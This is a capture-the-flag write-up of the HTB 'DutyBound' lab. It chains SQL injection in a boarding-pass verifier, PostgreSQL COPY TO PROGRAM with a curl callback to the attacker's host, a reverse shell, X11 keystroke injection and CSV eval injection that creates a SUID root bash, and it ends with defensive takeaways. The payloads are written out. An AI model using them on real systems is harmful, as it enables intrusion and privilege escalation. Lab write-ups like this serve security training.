# DutyBound: Technical Writeup (Public Copy)

**Target:** HTB DutyBound, Medium Linux · **Authorized lab exercise only**
**Chain:** BCBP boarding-pass parser -> SQL injection -> PostgreSQL `COPY TO PROGRAM` -> X11 keystroke injection -> group-writable CSV `eval` -> root

> Public writeups supplied hypotheses; every step was re-executed against the assigned lab host (`10.129.231.23`, vhost `airsnacks.htb`). Credentials and flags are redacted.

## 1. Reconnaissance

Full TCP scan: 22 (OpenSSH 8.9p1), 80 (nginx, redirects to HTTPS), 443 with CN `airsnacks.htb`. TheAirSnacks self-checkout app exposed `/browse`, `/cart`, `/health`, `/static/app.js`, and `POST /checkout/boarding-pass/verify` with a `raw` field.

An active cart was required: `POST /cart/add {"sku":"SNK-CRN"}` returned a session cookie.

## 2. Valid BCBP

The verifier parses IATA-format Bar Coded Boarding Pass strings and returns field-specific errors. A valid one-leg pass:

```python
def boarding_pass(airline_use="", origin="LHR"):
    fixed = (f"M1{'TEST/USER':<20}E{'ABC123':<7}"
             f"{origin:<3}{'JFK':<3}{'BA':<3}{'0123':<5}"
             f"298Y{'012A':<4}{'0001A':<5}1")     # 58 chars
    conditional = ">70B0WW6298BBA 03125" + airline_use
    return fixed + f"{len(conditional):02X}" + conditional
```

Submitting that with no airline-use data returned HTTP 200 with an `audit_ref` and eligibility token.

## 3. SQL injection

A single quote in the trailing airline-use region produced a PostgreSQL syntax error in an `INSERT INTO bp_scan_audit`. Error-based extraction confirmed `current_user = airsnacks_app` and that the role holds `pg_execute_server_program`. Stacked statements succeeded.

## 4. Code execution as postgres

```python
"x'); COPY (SELECT 'x') TO PROGRAM 'curl -s http://<tun0_ip>:8000/sql'; --"
```

The callback HTTP server received `GET /sql`, confirming execution. A reverse-shell script served over HTTP gave a shell as `postgres` (uid 114) on `dutyfree-kiosk7`.

## 5. Lateral movement via X11

`DISPLAY=:0` was accessible from the postgres account. Openbox binds Ctrl+Alt+T to `xterm`; python-Xlib XTEST injected the shortcut, then typed a command into the resulting `dutyfree-kiosk`-owned terminal. That produced a reverse shell as `dutyfree-kiosk` (member of `pos-ops`), and the user proof file was read.

## 6. Root via duty-rate eval

`/opt/vrs/data/duty-rates.csv` is group-writable by `pos-ops`; a root systemd path unit runs `/opt/vrs/bin/apply-duty-rates.sh`, which `eval`s each CSV row. Two crafted rows keep the assignment syntactically valid while executing a command:

```
x[$(cp /bin/bash /tmp/rootbash; chmod 6755 /tmp/rootbash)],45,20
x[$(id > /tmp/rootid)],45,20
```

A root-owned SUID bash resulted; `/tmp/rootbash -p -c 'cat /root/root.txt'` produced the root proof file. The original CSV and temporary binaries were restored/removed afterwards.

## 7. Defensive takeaways

Parameterize SQL; remove `pg_execute_server_program` from application roles; isolate X displays and disallow cross-user XTEST; make root-consumed input files root-owned; replace `eval` with strict parsing; run systemd units under dedicated unprivileged users.
